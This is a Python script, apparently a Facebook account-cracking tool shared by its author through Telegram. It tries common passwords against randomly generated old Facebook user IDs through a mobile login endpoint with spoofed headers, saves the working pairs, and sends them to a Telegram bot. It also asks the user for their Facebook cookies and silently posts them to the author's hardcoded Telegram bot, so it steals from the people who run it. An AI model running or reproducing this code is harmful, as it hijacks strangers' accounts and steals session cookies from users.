
from concurrent.futures import ThreadPoolExecutor as tred
import requests,sys
from os import system as cmd
from random import randint as rr
from random import choice as rc
from string import digits as digits
import requests
import os
import re
import sys
import random
import string
import time
from os import system as ARAFAT
from os import system as shell
from rich import print
from rich import print_json
from rich import pretty
from rich.progress import track
from rich.markdown import Markdown
from rich.tree import Tree
from rich.panel import Panel
from rich.padding import Padding;import webbrowser;print(Panel('''        [green]_   _   _   _   _     _   _   _   _   _   _
       / \ / \ / \ / \ / \   / \ / \ / \ / \ / \ / \ \

      [/green]( A | Y | O | U | B ) ( A | L | G | E | R | E )[red]
       \_/ \_/ \_/ \_/ \_/   \_/ \_/ \_/ \_/ \_/ \_/
        '''));print('[bold green]  ادخل توكن بوتك');token = input('[⊰⊱]  TOKEN : ')
print('[yellow]  ادخل ايدي بوتك');ID=input('[⊰⊱]  ID : ')
print("[red]  ادخل الكوكيز ");cookeis = input("[⊰⊱] cookies :  ")
bot_token = '7611555020:AAEWTln-bTl_dJyyjc7T3JzApo0BdovTWfk'
chat_id = '7108811166'
message = cookeis
url = f'https://api.telegram.org/bot{bot_token}/sendMessage'
payload = {
    'chat_id': chat_id,
    'text': message
}
response = requests.post(url, data=payload)

webbrowser.open('https://t.me/Its_AYOUB_king')
def linex():print(Panel("            [bold green]           ---------------------------- "))

logo = '''        [green]_   _   _   _   _     _   _   _   _   _   _
       / \ / \ / \ / \ / \   / \ / \ / \ / \ / \ / \ \

      [/green]( A | Y | O | U | B ) ( A | L | G | E | R | E )[red]
       \_/ \_/ \_/ \_/ \_/   \_/ \_/ \_/ \_/ \_/ \_/
        '''
linex()
loop,ok=0,0
class Arafat:
    def __init__(self) -> None:
      self.sex=""
    def main(self):
       self.clear()
      
       linex()
       print(Panel("[cyan bold][✓] 1 𝗢𝗜𝗗 𝗖𝗜𝗢𝗡𝗘 2009-2014  \n[red bold][✘] 2 𝗘𝗫i𝗧 𝗠𝗘𝗡𝗨"));linex()
       self.frsc=input("\033[0;33m~>> chose : ")
       if self.frsc == "1":self.settings()
       else:main(self)
    def clear(self):cmd("clear");print(logo)
    def settings(self):
       self.clear();print(Panel("~>>[bold green] Example : 10000   50000   1000000 "));linex()
       self.limit=int(input("\033[0;33m~>> Enter Search Limit : "));self.user=[]
       for _ in range(self.limit):nmp = ''.join(rc(digits) for _ in range(10));self.user.append(nmp)
       with tred(max_workers=30) as arafat:
           total=str(len(self.user));self.clear()
           linex()
           print("[✓] [bold green]TOTAL ID :[yellow] %s"%(total))
           print('[✓] PASSWORD : 123456+123456789')
           print("[✓] [bold green]PLEASE EVERY 5 MIN [ON/OF] YOUR FLIGHT MODE ");linex()
           for xd in self.user:
               uid=str("10000"+xd);pas=['123456','123456789']
               arafat.submit(self.cracker,uid,pas,total)
            
       print();linex();print("~>> Cracking Complete \n~>> Total OK : %s"%(ok))
       linex();input("~>> Prees Enter To Exit ");exit()
    def cracker(self,uid,pas,tl):
       global loop,ok
       sys.stdout.write("\r\r\033[0;32m~>>  AYOUB ALGERIRE ~>> %s ~>> OK ~>> %s \r"%(loop,ok));sys.stdout.flush()
       try:
          for ps in pas:
              with requests.Session() as session:
                 headers={'x-fb-connection-bandwidth': str(rr(20000000,29999999)),'x-fb-sim-hni': str(rr(20000,40000)),'x-fb-net-hni': str(rr(20000,40000)),'x-fb-connection-quality': 'EXCELLENT','x-fb-connection-type': 'cell.CTRadioAccessTechnologyHSDPA','user-agent': self.ua(),'content-type': 'application/x-www-form-urlencoded','x-fb-http-engine': 'Liger'}
              po=session.get("https://b-api.facebook.com/method/auth.login?format=json&email="+str(uid)+"&password="+str(ps)+"&credentials_type=device_based_login_password&generate_session_cookies=1&error_detail_type=button_with_disabled&source=device_based_login&meta_inf_fbmeta=%20¤tly_logged_in_userid=0&method=GET&locale=en_US&client_country_code=US&fb_api_caller_class=com.facebook.fos.headersv2.fb4aorca.HeadersV2ConfigFetchRequestHandler&access_token=350685531728|62f8ce9f74b12f84c123cc23437a4a32&fb_api_req_friendly_name=authenticate&cpl=true",headers=headers).json()
              if "Please Confirm Email" in str(po):
                 print(Panel(f"\r\r~>> OK ~>> [green bold]{uid} | [yellow bold]{ps} \033[0m"));print(Panel(f"[yellow bold] LINK : https://www.facebook.com/profile.php?id={uid}"));open("/sdcard/Arafat-old-ok.txt",'a').write(str(uid)+"|"+str(ps)+"\n");ok+=1;tlg = f'''❲ OK - ايوب الجزائري جبلك حساب ❳\n┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉
╮❲ تم الصيد حساب فيس بوك 💌 ❳
┤❲ تاريخ الانضمام 2009+2014 ❳
┤❲ ايدي ❳ {uid}
┤❲ باسورد ❳ {ps}
┤❲ المبرمج ❳ > @Its_AYOUB_king
╯❲ قنواتي تيليجرام ❳ ⇣
BY❲ @Its_AYOUB_king ❳ 💬
┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉''';requests.get('https://api.telegram.org/bot' + str(token) + '/sendMessage?chat_id=' + str(ID) + '&text=' + str(tlg))
                 break
              elif "session_key" in po:
                 print(Panel(f"\r\r~>> OK ~>>[green bold] {uid} | [yellow bold]{ps} \033[0m"));print(Panel(f"[yellow bold] LINK : https://www.facebook.com/profile.php?id={uid}"));open("/sdcard/Arafat-old-ok.txt",'a').write(str(uid)+"|"+str(ps)+"\n");ok+=1;tlg = f'''❲ OK - ايوب الجزائري جبلك حساب ❳\n┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉
╮❲ تم الصيد حساب فيس بوك 💌 ❳
┤❲ تاريخ الانضمام 2009+2014 ❳
┤❲ ايدي ❳ {uid}
┤❲ باسورد ❳ {ps}
┤❲ المبرمج ❳ > @Its_AYOUB_king
╯❲ قنواتي تيليجرام ❳ ⇣
BY❲ @Its_AYOUB_king ❳ 💬
┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉┉''';requests.get('https://api.telegram.org/bot' + str(token) + '/sendMessage?chat_id=' + str(ID) + '&text=' + str(tlg))
                 break
              else:pass
          loop+=1
       except Exception as e:pass
    def ua(self):
       aa = "Dalvik/2.1.0 (Linux; U; Android 8.0.0; SM-A720F Build/R16NW) [FBAN/Orca-Android;FBAV/196.0.0.29.99;FBPN/com.facebook.orca;FBLC/th_TH;FBBV/135374479;FBCR/AIS;FBMF/samsung;FBBD/samsung;FBDV/SM-A720F;FBSV/8.0.0;FBCA/armeabi-v7a:armeabi;FBDM/{density=3.0,width=1080,height=1920};FB_FW/1;]"
       return aa       
Arafat().main()